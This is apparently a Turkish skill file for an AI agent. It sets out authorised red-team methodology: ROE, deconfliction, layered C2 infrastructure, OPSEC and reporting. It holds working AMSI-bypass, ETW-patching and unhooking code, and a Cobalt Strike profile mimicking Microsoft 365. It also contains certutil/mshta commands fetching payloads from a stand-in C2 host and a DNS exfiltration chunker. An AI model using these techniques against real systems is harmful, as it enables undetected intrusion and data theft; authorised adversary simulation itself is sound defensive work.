---
name: offensive-advanced-redteam
description: "Kapsamlı kırmızı takım (red team) operasyon metodolojisi; planlamadan raporlamaya kadar tüm angajman yaşam döngüsünü ele alır. Angajman kapsam belirleme ve hareket kuralları (ROE) müzakeresi, redirector ve domain fronting ile çok katmanlı C2 altyapı tasarımı, malleable trafik profilleri ve beacon ustalığı, atıf (attribution) önleme ve gösterge (indicator) yönetimi dahil OPSEC disiplini, doğrudan syscalls ve unhooking ile EDR ve AMSI evasion teknikleri, kanıt zinciri (chain-of-custody) kontrollü veri toplama ve mor takım brifing akışlarıyla yapılandırılmış raporlamayı kapsar. Assumed-breach, dıştan-içeriye, içeriden tehdit ve hibrit fiziksel-siber angajman senaryolarını MITRE ATT&CK eşlemesiyle işler. Olgun savunmacılara karşı düşman simülasyonu angajmanı planlayan veya icra eden operatörleri hedefler."
---

# Gelişmiş Kırmızı Takım Operasyonları

Kırmızı takım angajmanları, gerçek dünyadaki düşmanları bir kuruluşun insanlarına,
süreçlerine ve teknolojisine karşı simüle eder. Sabit kapsamda zaaf keşfini maksimize eden
penetrasyon testlerinden farklı olarak, kırmızı takım operasyonları belirli hedefleri
savunmacılardan gizlenerek takip ederek tespit ve müdahale yeteneklerini sınar.
Nelerin serbest olduğuna dair hareket kuralları (ROE) altında çalışırsınız ve her eyleminiz
kasıtlı, belgelenmiş ve geri alınabilir olmalıdır. Bu skill, ilk planlamadan son brifinge
kadar tüm angajman yaşam döngüsünü kapsar.

## Hızlı Akış

1. Kapsamı, hareket kurallarını (ROE) ve deconfliction prosedürlerini müşteriyle müzakere edin.
2. Redirector'lar, yaşlanmış (aged) alan adları ve geçerli TLS ile katmanlı saldırı altyapısı kurun.
3. C2 profillerini hedefin meşru trafik desenleriyle harmanlanacak şekilde yapılandırın.
4. Saldırı zincirini sıkı OPSEC ile ve her eylemi kayıt altına alarak icra edin.
5. Verileri şifreleyerek toplayın ve hazırlayın (staging); kanıt zinciri tüm süreç boyunca korunur.
6. Uç nokta ve ağ savunmalarını test edilmiş bypass teknikleriyle atlatın.
7. Bulguları MITRE ATT&CK eşlemesiyle belgeleyin ve yapılandırılmış raporlamayla teslim edin.
8. Tespit boşluklarını ve düzeltme (remediation) durumunu doğrulamak için mor takım brifingi düzenleyin.

---

## Angajman Planlaması

Her kırmızı takım angajmanı, hem operatörü hem müşteriyi koruyan bir planlamayla başlar.
Bu faz atlanırsa kapsam anlaşmazlıkları, hukuki risk ve operasyonel başarısızlık gelir.

### Kapsam ve Hedefler

Neyi test ettiğinizi ve başarının neye benzediğini tanımlayın. Yaygın hedef tipleri:
veri sızdırma (veri eksfiltrasyonu — spesifik kayıtların veritabanından çekilmesi), alan
hakimiyeti (Domain Admin veya eşdeğerini elde etmek), iş süreci
kesintiye uğratma (kritik bir iş akışını durdurma yeterliliğini göstermek) ve fiziksel erişim
(kısıtlı bir alana girmek).

Kapsam dışı olanları açıkça belgeleyin: kesintiye tolerans gösteremeyen üretim sistemleri,
yetkilendirmesi olmayan üçüncü parti SaaS platformları, yıkıcı eylemler ve spesifik
kişilere (yöneticiler, hukuk müşavirleri) yönelik sosyal mühendislik.

### Hareket Kuralları (ROE)

ROE imzalı bir hukuki belgedir. İçermesi gerekenler:

- **Yetki penceresi**: izinli faaliyetin kesin tarih ve saatleri.
- **Yetkili teknikler**: hangi ATT&CK taktiklerine izin verildiği (örn. fiziksel erişim yok, tedarik zinciri saldırısı yok).
- **Bildirme eşikleri**: duraklamanız ve müşteriyi haber vermeniz gereken koşullar (örn. aktif tehdit aktörü keşfi, çocuk istismarı materyali bulma, yanlışlıkla veri silme).
- **Acil iletişim**: anında deconfliction için 7/24 telefon numarası, yalnız e-posta değil.
- **Hukuki kalkan**: Computer Fraud and Abuse Act (ABD), Computer Misuse Act (İngiltere) veya eşdeğer yerel yasaya atıfta bulunan açık yazılı yetki.

### Deconfliction

Savunmacıların gözlemlenen faaliyetin sizin operasyonunuz mu yoksa gerçek bir tehdit mi
olduğunu doğrulayabilmesi için bir deconfliction süreci kurun. Yaygın yaklaşımlar:

- **Güvenilir ajan modeli**: angajmanın yapıldığını bilen, güvenli bir kanaldan sizin faaliyetinizi doğrulayabilen veya reddedebilen savunmacı tarafındaki bir veya iki kişi.
- **Kod kelime sistemi**: kullandığınız araçlara veya trafiğe gömülü, savunmacıların güvenilir ajana sorabileceği benzersiz bir kod kelime.
- **Deconfliction kaydı**: yaptığınız her eylemin zaman damgalı kaydı; güvenilir ajana şifreli bir kanaldan yakın gerçek zamanlı paylaşılan.

```text
# Example deconfliction log entry
2026-08-25T14:32:00Z | OPERATOR: kai | ACTION: lateral-movement
  TARGET: 10.10.5.22 (WORKSTATION-FIN03)
  TECHNIQUE: T1021.006 (Windows Remote Management)
  TOOL: evil-winrm via SOCKS proxy
  NOTES: creds from LSASS dump on WORKSTATION-FIN01
  DECONF-CODE: REDTIGER-4482
```

### İletişim Güvenliği

Tüm operatör iletişimi uçtan uca şifreli kanallar üzerinden kullanılır. Şifrelenmemiş e-posta veya
Slack üzerinde asla hedef detaylarını konuşmayın. Gerçek-zamanlı koordinasyon için
adanmış (dedicated) bir şifreli mesajlaşma platformu (Signal, Wire veya self-hosted Matrix örneği)
kullanın. Dosya ve loglar karşılıklı kimlik doğrulamalı TLS veya GPG şifreli arşivler
üzerinden transfer edilir.

---

## Altyapı Kurulumu

Altyapınız, kırmızı takım angajmanını bir Kali VM'inden yürütülen penetrasyon testinden
ayırır. Dirençli, yalnızca sizin kılıf kimliğinize (cover identity) atfedilebilecek ve
bir varlığın yakılmasının (burning) operasyonu tehlikeye atmaması için segmentlenmiş bir
altyapı kurmaya zaman ayırın. Altyapı eylemlerini MITRE ATT&CK Resource Development
(TA0042) ile eşleyin.

### Katmanlı Mimari

Altyapıyı en az üç katmana ayırın:

| Katman | Amaç | Yakılma Toleransı | Örnek |
|------|---------|----------------|---------|
| T1 - Dağıtım | Phishing, payload barındırma | Yüksek (yakılmayı bekle) | Yaşlandırılmış domain + Mailgun |
| T2 - Kısa mesafe C2 | Etkileşimli operatör oturumları | Orta | VPS + Cloudflare tüneli |
| T3 - Uzun mesafe C2 | Kalıcılık callback'leri | Düşük (her şeye rağmen koru) | DNS-over-HTTPS beacon |

Her katman ayrı domainler, ayrı VPS sağlayıcıları ve ayrı operatör hesapları kullanır.
T2 yakılırsa, yeniden phishing yapmadan T3 üzerinden etkileşimli erişimi yeniden kurarsınız.

### Domain Yaşlandırma ve İtibar

Domainleri angajmandan en az 14-30 gün önce kaydedin. Yaşlandırma döneminde:

```bash
# Set up a basic landing page to build categorization
sudo certbot certonly --standalone -d ops-portal.example.com
echo "<html><body>Coming soon</body></html>" > /var/www/html/index.html

# Submit to categorization services
# Visit: https://sitereview.bluecoat.com/
# Visit: https://www.fortiguard.com/webfilter
# Categorize as "Business" or "Technology" - never "Uncategorized"

# Verify categorization after 7-10 days
curl -s "https://sitereview.bluecoat.com/resource/lookup" \
  -d "url=ops-portal.example.com" | jq .
```

Hedefin sektörüyle harmanlanan domain adları seçin. Hedef bir finans firmasıysa, oyun
siteleri yerine fintech SaaS ürünlerine benzeyen domainler daha inandırıcıdır.

### Redirector'lar ve Trafik Filtreleme

Takım sunucunuzu (team server) asla doğrudan internete açmayın; trafiği filtreleyip
yalnızca meşru beacon callback'leri ileten redirector'lar kullanın.

```nginx
# /etc/nginx/sites-available/redirector.conf
# Smart redirector: forward only traffic matching your C2 profile
server {
    listen 443 ssl;
    server_name ops-portal.example.com;

    ssl_certificate /etc/letsencrypt/live/ops-portal.example.com/fullchain.pem;
    ssl_certificate_key /etc/letsencrypt/live/ops-portal.example.com/privkey.pem;

    # Only forward requests with the correct URI and User-Agent
    location /api/v2/session {
        if ($http_user_agent !~* "Microsoft-Delivery-Optimization") {
            return 302 https://www.microsoft.com;
        }
        proxy_pass https://127.0.0.1:8443;
        proxy_ssl_verify off;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
    }

    # Everything else redirects to a legitimate site
    location / {
        return 302 https://www.microsoft.com;
    }
}
```

Takım sunucusu yönetim trafiği için, yönetim portlarını açmak yerine Cloudflare Zero Trust
tüneli veya SSH tüneli kullanın:

```bash
# Bind team server to localhost only
./teamserver 127.0.0.1 <password> /path/to/malleable.profile

# Create a Cloudflare tunnel for operator access
cloudflared tunnel create redteam-mgmt
cloudflared tunnel route dns redteam-mgmt mgmt.internal-ops.example.com
cloudflared tunnel run --url tcp://127.0.0.1:50050 redteam-mgmt

# Operators connect through the tunnel
# On operator machine:
cloudflared access tcp --hostname mgmt.internal-ops.example.com --url 127.0.0.1:50050
```

### VPS ve TLS Sertifikaları

Atıf direnci için kripto para veya ön ödemeli kart kabul eden VPS sağlayıcıları kullanın.
Altyapı detaylarını yargı onayı (due process) olmadan altyapı detaylarını kolluk kuvvetleriyle
serbestçe paylaşan sağlayıcılardan kaçının. Sertifikaları her daim genel bir CA'dan alın;
self-signed sertifikalar ağ izleme tarafından önemsizce parmak izine dönüştürülür.

```bash
# Generate a certificate with certbot
sudo certbot certonly --standalone -d c2.example.com

# Convert to Java Keystore for Cobalt Strike
openssl pkcs12 -export -in fullchain.pem -inkey privkey.pem \
  -out c2.pkcs12 -name c2 -passout pass:changeit
keytool -importkeystore -srckeystore c2.pkcs12 -srcstoretype pkcs12 \
  -destkeystore c2.store -deststorepass changeit -srcstorepass changeit
```

---

## C2 Ustalığı

Komuta kontrol (C2) operasyonun omurgasıdır. C2 trafiğiniz hedefin meşru ağ faaliyetiyle
harmanlanmalı ve savunmacı incelemesinden kalabilmelidir. MITRE ATT&CK Command and
Control (TA0011) ile eşleyin.

### Malleable Profiller ve Trafik Harmanlama

Malleable profilinizi yazmadan önce hedefin meşru trafiğini inceleyin. Hedef bir Microsoft
365 kuruluşuysa beacon trafiğiniz Office 365 API çağrılarına benzemelidir. AWS'yi yoğun
kullanıyorlarsa AWS SDK trafik desenlerini taklit edin.

```text
# Cobalt Strike malleable C2 profile excerpt - Microsoft 365 blend
set sleeptime "60000";
set jitter    "37";
set useragent "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0)";
set host_stage "false";

https-certificate {
    set keystore "c2.store";
    set password "changeit";
}

http-get {
    set uri "/api/v2.0/me/messages";
    client {
        header "Accept" "application/json";
        header "Authorization" "Bearer eyJ0eXAiOi...";
        metadata {
            base64url;
            prepend "ocp-client-id=";
            header "Cookie";
        }
    }
    server {
        header "Content-Type" "application/json; odata.metadata=minimal";
        header "X-MS-Request-Id" "a1b2c3d4-e5f6-7890-abcd-ef1234567890";
        output {
            base64url;
            prepend "{\"@odata.context\":\"https://outlook.office.com/api/v2.0/$metadata#Me/Messages\",\"value\":[{\"Body\":{\"Content\":\"";
            append "\"}}]}";
            print;
        }
    }
}

http-post {
    set uri "/api/v2.0/me/sendmail";
    client {
        header "Content-Type" "application/json";
        id {
            base64url;
            prepend "client-request-id=";
            header "Cookie";
        }
        output {
            base64url;
            print;
        }
    }
    server {
        header "Content-Type" "application/json";
        output {
            base64url;
            prepend "{\"status\":\"sent\",\"id\":\"";
            append "\"}";
            print;
        }
    }
}
```

### Sleep, Jitter ve Beacon Yönetimi

Aktif hands-on-keyboard oturumu dışında asla sıfır sleep aralığı kullanmayın; o durumda bile
1-3 saniye tercih edin. Boşta bekleyen beacon'lar için, callback zamanlamasının istatistiksel analizini
bozmak adına uzun sleep aralıkları ve yüksek jitter kullanın.

| Beacon Türü | Sleep | Jitter | Kullanım |
|-------------|-------|--------|----------|
| Etkileşimli (T2) | 5-10s | %30-50 | Aktif operatör oturumları |
| Boşta (T2) | 60-300s | %30-50 | Görev bekleniyor |
| Uzun mesafe (T3) | 12-24sa | %50 | Yalnız kalıcılık |
| Veri exfiltration | 30-60s | %20 | Veri hazırlığı sırasında |

Her beacon'a kill date (bitiş tarihi) tanımlayın. Angajman sona erdikten aylar sonra callback
yapan unutulmuş bir beacon, müşteri için hukuki sorumluluk ve kafa karışıklığı yaratır.

### Yedek Kanallar

C2'nizi yedek kanallar (fallback) ile tasarlayın ki tek bir iletişim yolunu kaybettiğinizde
implant'ı kaybetmeyesiniz. Tipik bir fallback zinciri:

1. Birincil: CDN üzerinden A alan adına HTTPS.
2. İkincil: alan adı B'ye DNS-over-HTTPS.
3. Üçüncül: alan adı C'ye DNS TXT sorguları.
4. Acil durum: sabitlenmiş IP'ye ICMP veya ham TCP (son çare, yüksek tespit riski).

Implant'ı her kanalı sırayla üstel gecikme (exponential backoff) ile deneyecek şekilde
yapılandırın. Tüm kanallar başarısız olursa implant, gürültülü başarısız bağlanma girişimleri
üretmek yerine uyku (dormant) moduna girip periyodik olarak tekrar denemelidir.

---

## OPSEC Disiplini

OPSEC hatası angajmanı erken bitirir. Yaptığınız her eylem iz bırakır ve göreviniz bu izleri
minimuma indirmek, kontrol altına almak ve sonunda temizlemektir. MITRE ATT&CK Defense
Evasion (TA0005) ile eşleyin.

### Atıf Önleme (Attribution Avoidance)

Kırmızı takım kimliğinizi, gerçek kimliğinizden ve diğer angajmanlardan ayırın:

- Tüm angajmanla ilgili gezinti ve kayıt işlemleri için adanmış bir VPN veya Tor kullanın.
- Domain ve VPS kayıtlarını angajman-özel takma adlarla ve tek kullanımlık e-posta adresleriyle yapın.
- Altyapıyı, domainleri veya araçları hiçbir angajmanda yeniden kullanmayın.
- Teslimat öncesi tüm dosyalardan metadata'yı temizleyin (görsellerdeki EXIF, Office belgelerinden yazar bilgisi, derlenmiş binary'den build yolları).

```bash
# Strip metadata from a phishing document
exiftool -all= phishing_doc.docx

# Verify no identifying metadata remains
exiftool phishing_doc.docx | grep -iE "author|creator|company|producer"

# Strip build paths from a compiled binary (Linux)
strip --strip-all implant
objcopy --remove-section=.note.gnu.build-id implant
```

### Araç İmza Yönetimi

Ticari ve açık kaynak araçların bilinen imzaları vardır. Varsayılan göstergelerden
kaçınmak için araçlarınızı uyarlayın:

- **Cobalt Strike**: varsayılan named pipe desenlerini, watermark ve process injection tekniklerini değiştirin. Asla varsayılan profili kullanmayın.
- **Mimikatz**: kaynak koddan rastgeleleştirilmiş fonksiyon adları ve string şifreleme ile derleyin veya `nanodump`, `PPLdump` veya `comsvcs.dll` üzerinden LSASS dökümü gibi alternatifler kullanın.
- **Impacket**: savunmacıların imzaladığı varsayılan servis adlarını, pipe adlarını ve banner'ları değiştirin.

### Gösterge Yönetimi ve Temizlik

Hedef ortama getirdiğiniz her göstergeyi (indDataSetChanged — düşen dosyalar, değiştirilen
registry anahtarları, oluşturulan servisler, eklenen planlanmış görevler, oluşturulan kullanıcı
hesapları) sürekli bir listede tutun. Angajman sonunda her artefaktı kaldırın veya müşteriye kendi
temizliği için eksiksiz bir liste verin.

```powershell
# Example cleanup script - remove all operator artifacts
# Run this ONLY after documenting everything in your engagement log

# Remove dropped files
Remove-Item -Force "C:\ProgramData\updater.exe"
Remove-Item -Force "C:\Windows\Temp\debug.log"

# Remove persistence mechanisms
Unregister-ScheduledTask -TaskName "WindowsUpdateCheck" -Confirm:$false
Remove-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" `
  -Name "Updater"

# Remove created accounts
Remove-LocalUser -Name "svc_backup$"

# Clear operator event log entries (provide log of cleared entries to client)
# WARNING: Only do this if explicitly authorized in the ROE
```

---

## Veri Yönetimi

Angajman sırasında topladığınız her veri parçası hassastır. Yanlış elleme hukuki sorumluluk doğurur
ve müşteri güvenini aşındırır. MITRE ATT&CK Collection (TA0009) ve Exfiltration
(TA0010) ile eşleyin.

### Toplama ve Şifreleme

Toplanan tüm veriyi anında şifreleyin. Düz metin (plaintext) kimlik bilgileri, PII veya
hassas işletme verisini operatör makinenizde veya buluta, şifrelemeden asla kaydetmeyin.

```bash
# Encrypt collected data before transfer
tar czf - loot/ | gpg --symmetric --cipher-algo AES256 \
  --batch --passphrase-file /path/to/engagement.key > loot.tar.gz.gpg

# Transfer via SCP to your secure evidence server
scp loot.tar.gz.gpg operator@evidence.internal:/engagements/2026-CLIENT/

# Verify integrity
sha256sum loot.tar.gz.gpg > loot.tar.gz.gpg.sha256
```

### Staging ve Exfiltration

Exfiltration öncesi veriyi kontrollü bir konumda hazırlayın (staging). Veriyi doğrudan kaynak
sistemden dışarı aktarmayın; önce hazırlık dizinine kopyalayın, sıkıştırın, şifreleyin,
sonra C2 kanalınız veya özel bir exfiltration yolu üzerinden transfer edin.

Büyük hacimler için DLP eşiklerini tetiklememek adına DNS üzerinden parçalı (chunked) transfer
kullanın veya dosyaları çok sayıda HTTP POST'a bölün:

```python
# Chunk a file for exfiltration over DNS TXT queries
import base64, os

def chunk_file(filepath, chunk_size=180):
    with open(filepath, 'rb') as f:
        data = base64.b32encode(f.read()).decode()
    chunks = [data[i:i+chunk_size] for i in range(0, len(data), chunk_size)]
    return chunks

# Each chunk becomes a DNS query: <chunk>.exfil.example.com
# Reassemble on your DNS server from query logs
```

### Kanıt Zinciri (Chain of Custody)

Tüm kanıtlar (evidence) için adli düzeyde kanıt zinciri (chain of custody) tutun:

- Her dosyayı toplama anında hash'leyin (minimum SHA-256).
- Veriye kimin, ne zaman ve neden eriştiğini kayıt altına alın.
- Kanıtları şifreli, erişim kontrollü depolamada saklayın.
- Belirlenen saklama süresi dolunca tüm müşteri verisini imha edin (tipik olarak rapor sonrası 30-90 gün).

---

## Evasion Teknikleri

Modern kurumsal ortamlar EDR, AMSI, ETW tabanlı telemetry ve davranışsal analizler kullanıyor.
Bu ortamlarda alarma yakalanmadan çalışmak için tekniklere ihtiyacınız var. MITRE ATT&CK
Defense Evasion (TA0005) ile eşleyin.

### AMSI Bypass

Antimalware Scan Interface (AMSI), PowerShell, VBScript, JScript ve .NET assembly yüklemelerini
denetler. Bu bağlamlarda şüpheli herhangi bir komutu çalıştırmadan önce onu bypass edin.

```powershell
# AMSI bypass via memory patching (patches AmsiScanBuffer to return clean result)
# This is a well-known technique; modify the pattern to avoid static signatures
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$f = $a.GetField('amsiInitFailed','NonPublic,Static')
$f.SetValue($null,$true)

# Alternative: patch the AmsiScanBuffer function directly
# Locate amsi.dll in memory and overwrite the scan function entry point
# with a RET instruction (0xC3) so it returns immediately
```

### ETW Patching

Event Tracing for Windows, telemetriyi EDR sensörlerine besler. ETW yamalamak (patching),
faaliyetinizin bu kanaldan loglanmasını engeller.

```csharp
// Patch EtwEventWrite in ntdll.dll to neutralize ETW logging
// Find the function address and overwrite with a RET (xC3)
IntPtr ntdll = GetModuleHandle("ntdll.dll");
IntPtr etwAddr = GetProcAddress(ntdll, "EtwEventWrite");
// Change memory protection, write 0xC3 (ret), restore protection
VirtualProtect(etwAddr, 1, 0x40, out uint oldProtect);
Marshal.WriteByte(etwAddr, 0xC3);
VirtualProtect(etwAddr, 1, oldProtect, out _);
```

### Unhooking ve Doğrudan Syscalls

EDR ürünleri API çağrılarını izlemek için ntdll.dll fonksiyonlarını hook'lar. ntdll.dll'in
temiz bir kopyasını yükleyerek veya doğrudan syscall kullanarak bu hook'ları atlayın.

```csharp
// Unhooking: read a clean copy of ntdll.dll from disk and overwrite
// the .text section of the loaded ntdll in memory
byte[] cleanNtdll = File.ReadAllBytes(@"C:\Windows\System32\ntdll.dll");
// Parse PE headers, find .text section, overwrite hooked .text with clean copy
// This removes all EDR inline hooks from ntdll functions

// Direct syscalls: call the kernel directly, bypassing ntdll entirely
// Use tools like SysWhispers3 or HellsGate to resolve syscall numbers at runtime
// Example: NtAllocateVirtualMemory via direct syscall instead of VirtualAllocEx
```

SysWhispers yaklaşımı, syscall'ları doğrudan çağıran ve kullanıcı-alanı (userland) hook'larını
tamamen bypass eden assembly stub'ları üretir. HellsGate ve HalosGate ise çalışma süresinde
ntdll.dll'in export tablosunu okuyarak syscall numaralarını dinamik olarak çözer.

### LOLBins ve Living Off the Land

Özel araçlar yerine yerleşik Windows binary'lerini tercih edin. Savunmacılar bu binary'lerin
çalışan halde görmeyi bekler ve komut satırı argümanları şüpheli değilse alarm çıkarmayabilir.

| LOLBin | Kullanım | ATT&CK Tekniği |
|--------|----------|------------------|
| `certutil.exe` | Dosya indirme, base64 decode | T1105, T1140 |
| `mshta.exe` | HTA payload çalıştırma | T1218.005 |
| `rundll32.exe` | DLL yükleme, export çalıştırma | T1218.011 |
| `regsvr32.exe` | COM üzerinden scriptlet çalıştırma | T1218.010 |
| `wmic.exe` | Süreç oluşturma, lateral movement | T1047 |
| `bitsadmin.exe` | BITS üzerinden dosya indirme | T1197 |
| `curl.exe` | Dosya indirme (Windows 10+) | T1105 |
| `msbuild.exe` | Satır-içi C# task çalıştırma | T1127.001 |

```powershell
# Download a file using certutil (common LOLBin technique)
certutil -urlcache -split -f https://c2.example.com/payload.bin C:\Windows\Temp\payload.bin

# Execute an HTA payload via mshta
mshta https://c2.example.com/payload.hta

# Use MSBuild to execute inline C# (bypasses application whitelisting)
# Requires a .csproj or .xml file with inline Task containing your code
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.xml
```

---

## Raporlama

Rapor, kırmızı takım angajmanının asıl teslimatıdır. Bulguları hem üst yönetim hem de
teknik savunmacılara iletmelidir.

### Rapor Yapısı

Raporu farklı kitleler için ayrı bölümler halinde düzenleyin:

1. **Yönetici özeti** (1-2 sayfa): teknik olmayan dilde iş etkisi. Bir saldırgan ne yapılabilir? Kuruluş için risk nedir?
2. **Angajman panoraması**: kapsam, hedefler, zaman çizelgesi, metodoloji ve karşılaşılan sınırlamalar.
3. **Saldırı anlatımı**: ilk erişimden hedef tamamlanmasına kadar saldırı zincirinin zaman damgaları ve ekran görüntüleriyle kronolojik bir anlatımı.
4. **Teknik bulgular**: her bulgunun tanım, etkilenen sistemler, MITRE ATT&CK eşlemesi, kanıt (ekran görüntüsü, log), risk seviyesi ve düzeltme önerisiyle belgelenmesi.
5. **MITRE ATT&CK ısı haritası**: angajman sırasında kullanılan tüm tekniklerin görsel haritası; tespitin nerede başarılı olduğu ve nerede başarısız olduğu vurgulanır.
6. **Düzeltme yol haritası**: öncelikli öneriler listesi; çaba ve etkiye göre gruplanmış.
7. **Gösterge eki**: angajman sırasında uygulanan tüm IOC'lerin (IP, domain, dosya hash, kullanıcı hesabı, registry anahtarları) eksiksiz listesi.

### Mor Takım Brifingi

Brifing, angajmanın maksimum değer ürettiği yerdir. Detaylar henüz taze iken, rapor teslimatından
bir hafta içinde düzenleyin.

- Kırmızı ve mavi takım bir aradayken saldırı zincirini adım adım gözden geçirin.
- Her adımda sorun: mavi takım bunu tespit etti mi? Etti ise ne kadar hızlı? Etmediyse neden?
- Spesifik tespit boşluklarını belirleyin ve loglama, alarm (alerting) veya araç eksikliklerine eşleyin.
- İzlemeyi atlatan teknikler için tespit kuralı (detection rule) geliştirmek konusunda birlikte çalışın.
- Savunmacıların araçlarını ayarlabilmesi için spesifik teknikleri kontrollü ortamda tekrar oynatın (replay).

---

## Angajman Senaryoları

### Assumed Breach (Varsayılan İhlal)

Bir başlangıç dayanak noktasıyla (standart kullanıcı kimlikleri olan bir iş istasyonu) başlar,
post-exploitation'a odaklanırsınız: lateral movement, yetki yükseltme ve hedef tamamlama.
İlk erişime zaman harcamadan iç tespit ve müdahaleyi sınar. Öncelikle TA0008
(Lateral Movement), TA0004 (Privilege Escalation) ve TA0006 (Credential Access) ile eşler.

### Dıştan İçeriye

İnternetten başlayan tam saldırı zinciri. OSINT, phishing veya dışarıdan istismar, ilk erişim
ve post-exploitation dizisinin tamamını içerir. TA0043 (Reconnaissance)'dan TA0010
(Exfiltration)'a kadar tüm kill chain'i sınar.

### İçeriden Tehdit

Meşru kimlik bilgilerine ve fiziksel erişime sahip kötü niyetli bir çalışanı simüle edin.
İçeriden birinin yapabileceği zarara odaklanın: rolü dışındaki verilere erişme, fikri mülkiyet sızdırma
veya sistemlere sabotaj. Veri kaybı önleme (DLP), erişim kontrolleri ve davranışsal analizi sınar.

### Fiziksel ve Siber Hibrit

Fiziksel sızmayı (tailgating, kart klonlama, lock picking) siber operasyonlarla birleştirin.
Fiziksel erişim sırasında bir ağ implant'ı (drop box) yerleştirin ve ilk dayanak noktanız olarak
kullanın. Siber savunmalarla beraber fiziksel güvenlik kontrollerini sınar.

---

## Angajman Cheat Sheet

```text
PHASE               KEY ACTIONS                                    ATT&CK TACTIC
-----------------------------------------------------------------------------------
Planning            Scope, ROE, deconfliction, legal auth          --
Infrastructure      Domain aging, VPS, redirectors, TLS            TA0042
Initial Access      Phishing, exploitation, physical               TA0001
Execution           Loader -> minimal implant -> full C2           TA0002
Persistence         Registry, scheduled tasks, DLL hijack          TA0003
Priv Escalation     Token manipulation, UAC bypass, kerberoast     TA0004
Defense Evasion     AMSI bypass, ETW patch, unhook, LOLBins        TA0005
Credential Access   LSASS dump, kerberoast, DCSync                 TA0006
Discovery           AD enumeration, network scanning               TA0007
Lateral Movement    WinRM, SMB, DCOM, RDP hijack                   TA0008
Collection          Stage sensitive data, encrypt                  TA0009
Exfiltration        DNS tunnel, HTTPS chunked, cloud storage       TA0010
C2                  Malleable profiles, sleep/jitter, fallbacks    TA0011
Cleanup             Remove artifacts, verify, document             --
Reporting           Narrative, findings, ATT&CK map, debrief       --
```

```text
OPSEC RULES (NON-NEGOTIABLE)
  - Team server binds to 127.0.0.1 only; all external access via redirector/tunnel
  - Kill dates on every beacon; no exceptions
  - Zero-sleep only during active hands-on-keyboard; 60s+ otherwise
  - Encrypt all collected data immediately; never store plaintext credentials
  - Separate infrastructure per tier; burning T1 must not expose T3
  - Strip metadata from all delivered files
  - Log every action with timestamp, target, technique, and deconfliction code
  - Never reuse infrastructure, domains, or tooling across engagements

INFRASTRUCTURE QUICK REFERENCE
  Redirector:   nginx/apache with URI + User-Agent filtering
  Tunnel:       cloudflared, SSH, or WireGuard to team server localhost
  Domain age:   minimum 14 days; 30 preferred; categorize within first week
  TLS:          Let's Encrypt or commercial CA; never self-signed
  DNS:          separate registrar from hosting; enable WHOIS privacy

C2 PROFILE CHECKLIST
  [ ] host_stage = false (disable staging)
  [ ] sleep/jitter configured per beacon tier
  [ ] User-Agent matches target's legitimate traffic
  [ ] URIs mimic real application endpoints
  [ ] Memory obfuscation enabled (sleep_mask, obfuscate)
  [ ] Valid TLS certificate in keystore
  [ ] Spawn-to process set to legitimate binary (not rundll32)
  [ ] Named pipes randomized (not default CS pattern)
```

---

## Ana Kaynaklar

- MITRE ATT&CK Enterprise Matrix: https://attack.mitre.org/matrices/enterprise/
- MITRE ATT&CK Navigator: https://mitre-attack.github.io/attack-navigator/
- Red Team Operations with Cobalt Strike (Raphael Mudge): https://www.cobaltstrike.com/training
- SpecterOps Red Team Operations kursları: https://specterops.io/training
- CISA Red Team Sharing Guide: https://www.cisa.gov/resources-tools/resources/cisa-red-team-sharing-guide
- TIBER-EU Çerçevesi (tehdit istihbaratına dayalı etik kırmızı takım): https://www.ecb.europa.eu/paym/cyber-resilience/tiber-eu/html/index.en.html
- PTES (Penetration Testing Execution Standard): http://www.pentest-standard.org/
- LOLBAS Projesi (Living Off The Land Binaries): https://lolbas-project.github.io/
- SysWhispers3: https://github.com/klezVirus/SysWhispers3
- HellsGate / HalosGate: https://github.com/am0nsec/HellsGate
